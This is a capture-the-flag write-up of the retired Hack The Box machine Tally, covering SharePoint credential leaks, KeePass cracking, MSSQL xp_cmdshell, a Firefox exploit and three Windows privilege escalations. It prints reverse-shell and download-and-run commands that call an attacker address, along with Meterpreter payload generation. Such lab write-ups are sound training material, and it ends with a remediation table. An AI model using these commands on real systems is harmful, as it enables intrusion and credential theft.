# Hack The Box — Tally

**Platform:** Hack The Box
**Status:** Retired — safe to publish per HTB policy (released 04 Nov 2017, retired 28 May 2018)
**Difficulty:** Hard (officially rated — worth flagging since this box is considerably more involved than a typical first-pass Windows box)
**OS:** Windows Server 2016
**Target IP:** 10.10.10.59
**Domain/Hostname:** TALLY (workgroup-style NetBIOS name, not an AD domain)
**Skills:** SharePoint unauthenticated content disclosure, FTP credential reuse, KeePass (.kdbx) offline cracking, MSSQL `xp_cmdshell` abuse, CVE-2016-1960 (Firefox `nsHtml5TreeBuilder` use-after-free), scheduled-task file overwrite, `SeImpersonatePrivilege` abuse (Potato-family token impersonation), CVE-2017-0213 (Windows COM Aggregate Marshaler EoP)
**Redaction note:** Plaintext credentials, hashes, and flag contents are replaced with `[REDACTED]` below. Every command, path, and technique needed to reproduce the chain is left intact.

## Summary
Tally is a deliberately multi-path Windows box designed by Egre55, offering several legitimate routes through both initial access and privilege escalation rather than a single "intended" chain. The entry point is an unauthenticated SharePoint site that leaks FTP credentials through a document library; those credentials unlock an FTP share containing a KeePass database and an old Firefox installer — two independent threads that both lead to code execution as `sarah` (one via a cracked KeePass password that cascades into SMB share access and an MSSQL credential, the other via a client-side browser exploit). From there, three separate privilege-escalation routes are available: hijacking a scheduled task's backing script, abusing a `SeImpersonatePrivilege` token with a Potato-family tool, and exploiting a COM marshaling vulnerability (CVE-2017-0213) directly. The box is a good demonstration of how real engagements rarely have one "correct" path — different footholds and different local privileges can all converge on the same objective.

## Enumeration

### Nmap
| Port | Service | Notes |
|---|---|---|
| 21/tcp | FTP | Microsoft ftpd; anonymous login disabled |
| 80/tcp | HTTP (IIS 10.0) | Redirects to a SharePoint site named "Tally"; `_layouts/15/start.aspx` in the redirected URL is the first clue this is SharePoint rather than a generic IIS site |
| 135/tcp | msrpc | Standard Windows RPC endpoint mapper |
| 139/tcp, 445/tcp | NetBIOS / SMB | No null-session access without credentials |
| 1433/tcp | MSSQL | SQL Server 2016; unusable until a `sa`/application credential is found |
| 5985/tcp | WinRM | Present but equally unusable without credentials |
| (additional high ports: 81, 15567, 32843-32846, 47001, 49664-49670) | HTTP-API / dynamic RPC | Typical of a SharePoint host, which registers several auxiliary HTTP listeners and RPC endpoints |

The hostname `TALLY` surfaces in the SMB/RPC banner grabs, which matters because SharePoint sites frequently behave differently (or refuse to load correctly) when accessed by IP instead of by the hostname they were provisioned under — adding it to `/etc/hosts` is a standard SharePoint-specific enumeration step, not just a convenience.

### SharePoint content discovery
With FTP locked to anonymous and SMB/MSSQL/WinRM all gated behind credentials, port 80 is the only real unauthenticated surface. SharePoint's default landing page reveals nothing on its own, but SharePoint's URL structure is well-documented and predictable, so a SharePoint-specific wordlist (rather than a generic web wordlist) against known administrative/content paths is the efficient move here — directories like `_layouts/15/` are fixed, versioned system paths rather than arbitrary content, so brute-forcing *inside* them is far more productive than brute-forcing the site root.

`_layouts/15/viewlsts.aspx` (the "View All Site Content" page) was the key hit — this page is meant for authenticated users to browse every list/library on the site, but on a misconfigured install it can render without authentication, exposing:
- **Shared Documents** (a document library) — containing a file named `ftp-details.docx`, created/modified by `tally\administrator`, which contains plaintext FTP credentials.
- **Site Pages** — containing a "Finance Team" page listing several employee first names (`sarah`, `tim`, `rahul`) plus a service account name, `ftp_user`.

Neither leak is a code-level vulnerability in SharePoint itself — it's an access-control misconfiguration on specific lists/libraries that should have required authentication but didn't. This distinction matters for the remediation table: the fix isn't "patch SharePoint," it's "don't put credentials in document libraries, and audit list-level permissions."

## Initial Access

### FTP — credential reuse from the SharePoint leak
The leaked password had no username attached in the document itself, but combined with the `ftp_user` service-account name found separately on the Finance Team page, the pairing was obvious:

```
ftp 10.10.10.59
# user: ftp_user
# pass: [REDACTED]
```

This is a straightforward credential-reuse chain — the vulnerability is really "secrets were stored in a document library with the wrong access scope," and FTP just happens to be the system that trusted those same secrets.

Pulling everything down with `mget *` surfaced:
- `Intranet/Binaries/Firefox Setup 44.0.2.exe` — an old, specifically-versioned Firefox installer. A named, old browser version sitting on a file share is a strong hint that it's there deliberately as an exploitable artifact rather than incidental software.
- `To-Upload/employees.xlsx` and a `Users` directory containing real Windows account names (`Administrator`, `Ekta`, `Jess`, `Paul`, `Rahul`, `Sarah`, `Stuart`, `Tim`, `Yenwi`) — useful for later credential-spray/username-confirmation purposes.
- `Users/Tim/Files/tim.kdbx` — a KeePass 2.x password database.
- `Users/Sarah/notes.txt` referencing decommissioning an Orchard CMS instance and uninstalling SQL Server 2016 — operational chatter that later explains why a leftover SQL Server connection string exists on disk even though the "current" SQL Server is different.

### Cracking the KeePass database
KeePass 2.x `.kdbx` files store a password-derived master key protected by AES (and, depending on version, Argon2/ChaCha20); the database itself can't be opened without deriving that key, so the attack is purely offline and depends on password strength, not any KeePass vulnerability.

```
keepass2john tim.kdbx > tim.hash
hashcat -m 13400 tim.hash rockyou.txt
```

`-m 13400` is hashcat's KeePass 1/2 AES mode, which correctly reconstructs the database's key-derivation parameters (transform rounds, seed, etc.) before attempting a password guess — a generic AES brute force without that context would never succeed. The wordlist attack succeeded because the master password was a plain dictionary-adjacent string:

```
KeePass master password: [REDACTED]
```

With the database open (via `kpcli`), its entries are plain forms data — it's a secrets vault, so every stored "note" is effectively a reusable credential:

```
kpcli> open tim.kdbx
kpcli> find .
kpcli> show -f 0
kpcli> show -f 1
```

Two credential pairs were recovered:
```
[REDACTED] (cisco-themed service account)
[REDACTED] (Finance Windows account)
```

### SMB share access via the recovered Finance credential
The Finance credential was tested directly against SMB rather than guessed blind, which is the right order of operations once you have a specific, recently-recovered credential to validate:

```
crackmapexec smb 10.10.10.59 -u Finance -p '[REDACTED]'
crackmapexec smb 10.10.10.59 -u Finance -p '[REDACTED]' --shares
```

This confirmed access to a non-default share, `ACCT`. Rather than pulling every file down flat with `smbclient`'s `mget *` (which dumps the whole tree with no directory structure and makes later triage painful), mounting the share directly preserves the folder layout and lets you browse it like a local filesystem:

```
sudo mount -t cifs -o user=Finance,pass='[REDACTED]' //10.10.10.59/ACCT /mnt
```

Two files in the mounted share mattered:
- `zz_Archived/SQL/conn-info` — a stale MSSQL connection string with a `sa` credential. This one *didn't* authenticate against the live SQL Server — consistent with Sarah's notes.txt mentioning the old SQL Server 2016 instance being decommissioned, this was simply an outdated credential left behind in an archive folder.
- `zz_Migrations/Binaries/tester.exe` — an unusual standalone executable sitting in what's otherwise a document archive, worth static analysis rather than execution.

### Extracting a live MSSQL credential from a binary
Running `strings` against `tester.exe` is a quick, safe first pass on an unknown binary — connection strings, hardcoded credentials, and debug paths are frequently left in plaintext in compiled .NET/native tools that were never meant to leave a dev machine:

```
strings -n 10 tester.exe | less
```

This surfaced a live ODBC connection string with a working `sa` password:

```
DRIVER={SQL Server};SERVER=TALLY,1433;DATABASE=orcharddb;UID=sa;PWD=[REDACTED]
```

Unlike the archived `conn-info` credential, this one belongs to the *current* SQL Server instance (note the `orcharddb` database name, matching the Orchard CMS referenced in Sarah's notes) and authenticates successfully.

## Shell as sarah

Two independent routes reach a foothold as `tally\sarah` — the box intentionally supports both so that whichever thread a player follows first (MSSQL access vs. the Firefox installer) still leads somewhere.

### Path 1 — MSSQL `xp_cmdshell`
With a working `sa` credential, Impacket's `mssqlclient.py` gives an interactive SQL session with built-in helper commands:

```
mssqlclient.py sa:'[REDACTED]'@10.10.10.59
SQL> enable_xp_cmdshell
SQL> xp_cmdshell whoami
```

`xp_cmdshell` is a stored procedure that lets a sufficiently privileged SQL login execute arbitrary OS commands under the context of the SQL Server service account — here, `tally\sarah`, meaning SQL Server itself is running as (or impersonating) that domain/local user rather than a dedicated service account, which is itself a hardening gap worth calling out in the remediation table. The command confirmed execution as `sarah`, but `xp_cmdshell`'s output channel is awkward for interactive work and runs in a 32-bit subprocess context on this host, so the practical next step is pivoting to a full reverse shell:

```
# attacker
rlwrap -cAr nc -lvnp 443

# via xp_cmdshell
xp_cmdshell powershell -e <base64-encoded PowerShell reverse shell>
```

Base64-encoding the payload sidesteps quoting/escaping problems that plain inline PowerShell commands run into when passed through `xp_cmdshell`'s command-line parsing.

### Path 2 — CVE-2016-1960 (Firefox `nsHtml5TreeBuilder` use-after-free)
The Firefox 44.0.2 installer found on the FTP share is a deliberate planted artifact: Firefox 44.0.2 is vulnerable to CVE-2016-1960, an integer underflow in the HTML5 parser's `nsHtml5TreeBuilder` class that leads to a use-after-free when end tags are mishandled during SVG/foreign-content parsing (ZDI-CAN-3545). The public PoC (`exploit-db 42484`) sprays fake heap objects, hijacks a freed `Uint32Array` to gain arbitrary read/write, and then executes attacker-supplied shellcode — originally launching `calc.exe` as a proof of concept.

```
searchsploit -m windows/remote/42484.html
```

Weaponizing the PoC for this box means replacing the `calc.exe` shellcode with a PowerShell download-cradle one-liner:

```
powershell -c iex(iwr('http://10.10.14.6/lord.ps1'))
```

Because the PoC's shellcode is injected as a raw byte sequence rather than a string, the replacement command has to be converted to its hex-escaped (`\x..`) representation and padded so its length is a multiple of 4 — the exploit's shellcode-writing primitive breaks on misaligned lengths, a known quirk of this particular PoC rather than a general x86 shellcoding requirement. `lord.ps1` itself is just a base64-encoded PowerShell reverse shell, no different in content from the one used in Path 1.

Since this is a client-side exploit, it requires the victim (`sarah`) to actually open the crafted page in the vulnerable Firefox build — the realistic delivery mechanism is hosting `sploit.html` behind an `index.html` that auto-redirects, and waiting:

```
sudo rlwrap -cAr nc -lvnp 445
```

Both paths land in the same place — an interactive shell as `tally\sarah` — at which point the user flag is accessible.

```
Flag (user.txt): [REDACTED]
```

## Privilege Escalation

Three independent routes reach SYSTEM from `sarah`, again reflecting the box's "many valid paths" design.

### Path 1 — Scheduled task script overwrite
Enumeration of `sarah`'s desktop turned up `SPBestWarmUp.ps1` and its companion exported scheduled-task definition, `SPBestWarmUp.xml`. SharePoint farms commonly use warm-up scripts like this to pre-load site content into IIS's cache on a timer — the XML confirmed this one runs **hourly**, as **Administrator**, executing the PowerShell script directly by path. Checking the script's ACL showed `sarah` has full write control over it:

```
icacls SPBestWarmUp.ps1
```

Because the Task Scheduler invokes the file by *path*, not by content hash or signature, and because the task runs as a different (higher-privileged) principal than the user who can write to the file, this is a textbook scheduled-task hijack: whoever can write the backing script inherits whatever identity the task runs as, the next time it fires.

```
echo "<reverse shell payload, port 444>" > SPBestWarmUp.ps1
rlwrap -cAr nc -lnvp 444
# wait up to an hour for the task to fire
```

```
Flag (root.txt): [REDACTED]
```

### Path 2 — `SeImpersonatePrivilege` abuse via SweetPotato
`sarah`'s shell is also the context in which the MSSQL service is running (or impersonating), and Windows services frequently run with `SeImpersonatePrivilege` so they can act on behalf of connecting clients — a privilege that, when held by a non-SYSTEM account, is a well-known full-SYSTEM escalation vector (the "Potato" family: RottenPotato, JuicyPotato, PrintSpoofer, and here, SweetPotato). Confirming the privilege is present is the first check:

```
whoami /priv
```

SweetPotato (and its predecessors) work by coercing a privileged local NT service into authenticating to an attacker-controlled listener — classically via NTLM relay against a local COM/RPC or BITS/DCOM endpoint — and then using the impersonation token obtained from that authentication to spawn a process as SYSTEM. The underlying primitive is the same across every Potato variant: any account with `SeImpersonatePrivilege` can turn a captured SYSTEM-level authentication into SYSTEM-level code execution, regardless of what other permissions the account otherwise lacks.

```
.\sp.exe -p "\programdata\nc64.exe" -a "-e powershell 10.10.14.6 446"
nc -lnvp 446
```

### Path 3 — CVE-2017-0213 (Windows COM Aggregate Marshaler EoP)
The box also ships with a known-vulnerable hotfix state detectable via `systeminfo` — missing `KB4015217` confirms the host is exploitable for CVE-2017-0213, a type-confusion vulnerability in the Windows COM Aggregate Marshaler / `IRemUnknown2` interface. The public PoC abuses a fake COM object and the BITS `SetNotifyInterface` call to trigger the type confusion, then uses a symbolic-link redirection of `C:` plus a scriptlet moniker to achieve command execution as SYSTEM — it is a genuine local privilege-escalation primitive, not a theoretical CVSS-only finding (it's since been observed used by real threat actors, including post-WannaCry/EternalBlue-era intrusions).

The wrinkle on this specific box: a note on `sarah`'s desktop states that any `cmd.exe` execution outside the Windows directory is blocked (an AppLocker-style restriction), and the stock PoC's payload mechanism launches `cmd.exe` directly — which this control would intercept. The fix is substituting the PoC's execution target for something that isn't `cmd.exe`:

```
nc64.exe -e powershell 10.10.14.6 447
```

The exploit source needs to be compiled (as x86, matching the target's architecture expectations) before use — building it in a toolchain like Visual Studio/VS Code with the MSVC toolset is the practical route. Because the exploit needs to run from an *interactive* process context rather than a one-shot console execution to reliably trigger, pivoting through Meterpreter makes orchestration easier than juggling multiple raw shells:

```
msfvenom -p windows/x64/meterpreter/reverse_tcp -f psh -o met.ps1 LHOST=10.10.14.6 LPORT=4443
```

```
msfconsole
use exploit/multi/handler
set LHOST 10.10.14.6
set LPORT 4443
run
```

```
# on target
iex(iwr http://10.10.14.6/met.ps1)
```

Once the Meterpreter session lands, migrating into a stable, already-interactive process (`explorer.exe`) avoids the handler session dying if the spawning shell exits:

```
ps
migrate <explorer.exe PID>
shell
cd C:\programdata
<run the compiled CVE-2017-0213 exploit>
```

The compiled exploit was built to call out to `nc64.exe` on completion, so a listener on the matching port catches the resulting SYSTEM shell:

```
nc -lnvp 447
```

```
whoami
# nt authority\system
Flag (root.txt): [REDACTED]
```

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Unauthenticated SharePoint content disclosure | List/library-level permissions not enforced on `_layouts/15/viewlsts.aspx` and the exposed document library/site page | Audit SharePoint list and library permissions explicitly; never rely on "no visible link" as access control |
| Credentials stored in a document library | FTP password placed in a plain `.docx` file reachable by anyone who can browse the library | Use a secrets manager/vault for service credentials; never store them in general-purpose document storage |
| Weak/reused KeePass master password | Dictionary-crackable master password protecting a shared-looking vault | Enforce long, high-entropy master passwords for password-manager databases; treat `.kdbx` files as high-value targets requiring strict access control even at rest |
| Stale credentials left in archived files | Old SQL Server connection string retained in an "archived" share after decommissioning | Purge or redact credentials from archived/retired configuration before leaving them on a share |
| Hardcoded credentials in a compiled binary | `tester.exe` embedded a live `sa` password in a plaintext connection string | Never hardcode credentials in binaries; use managed identities or runtime secret injection instead |
| MSSQL service running as a privileged interactive user, with `xp_cmdshell` enabled | SQL Server executing in the context of a real domain/local account rather than a minimally-privileged service account; `xp_cmdshell` left enabled | Run SQL Server under a dedicated low-privilege service account; disable `xp_cmdshell` unless explicitly required and tightly access-controlled |
| Outdated Firefox 44.0.2 retained on a file share | Legacy, vulnerable browser installer (CVE-2016-1960) left accessible and apparently still in use | Patch/update browsers promptly; remove outdated installers from shared storage entirely |
| Writable scheduled-task script run by a higher-privileged principal | `sarah` held write access to a `.ps1` invoked hourly by an Administrator-context scheduled task | Apply least-privilege ACLs to any script invoked by a scheduled task; the ACL on the *script* must match the trust level of the *task*, not the user who authored it |
| `SeImpersonatePrivilege` held by a service account | Standard Windows service-account behavior that becomes a full SYSTEM escalation when combined with local code execution | Apply Potato-family mitigations (patch for the specific RPC/DCOM/BITS primitives used, restrict token privileges where feasible, monitor for anomalous local NTLM authentication) |
| Missing hotfix for CVE-2017-0213 | `KB4015217` not applied, leaving the COM Aggregate Marshaler type-confusion bug exploitable | Apply Microsoft's May 2017 security updates; maintain a patch cadence for local-EoP CVEs, not just remote-RCE ones |

## Tools Used
- `gobuster` / `feroxbuster` with a SharePoint-specific wordlist
- `ftp`
- `keepass2john`, `hashcat` (`-m 13400`), `kpcli`
- `crackmapexec`, `smbclient`, `mount -t cifs`
- `strings`
- Impacket `mssqlclient.py`
- `searchsploit`, the CVE-2016-1960 exploit-db PoC (42484)
- SweetPotato
- A compiled CVE-2017-0213 PoC, `msfvenom`, `msfconsole` (multi/handler)
- `nc` / `rlwrap`
